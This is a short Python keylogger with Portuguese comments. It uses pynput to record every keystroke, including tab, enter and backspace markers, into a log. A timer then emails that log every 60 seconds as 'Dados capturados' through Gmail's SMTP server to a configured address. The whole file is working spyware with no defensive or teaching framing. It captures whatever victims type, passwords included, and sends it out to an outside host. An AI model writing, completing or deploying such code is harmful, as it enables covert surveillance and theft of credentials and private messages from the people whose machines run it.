from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# Configurações de email
EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""

def enviar_email():
    global log
    
    # Reinicia o timer para rodar esta função novamente em 60 segundos
    Timer(60, enviar_email).start()

    # Só executa o envio se houver algo gravado no log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Dados capturados'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg) # Corrigido de sendmensage para send_message
            server.quit()
            print("Email enviado com sucesso!")
            
            # Limpa o log apenas após enviar (ou tentar)
            log = "" 
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "[TAB]"
        elif key == keyboard.Key.backspace:
            # Opcional: remover o último caractere em vez de escrever [BACKSPACE]
            # log = log[:-1] 
            log += "[BACKSPACE]"
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            pass # Ignora ctrl, shift, alt, etc.

# Iniciar o listener e o loop de envio
# Chamamos enviar_email() uma vez para iniciar o timer
enviar_email()

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()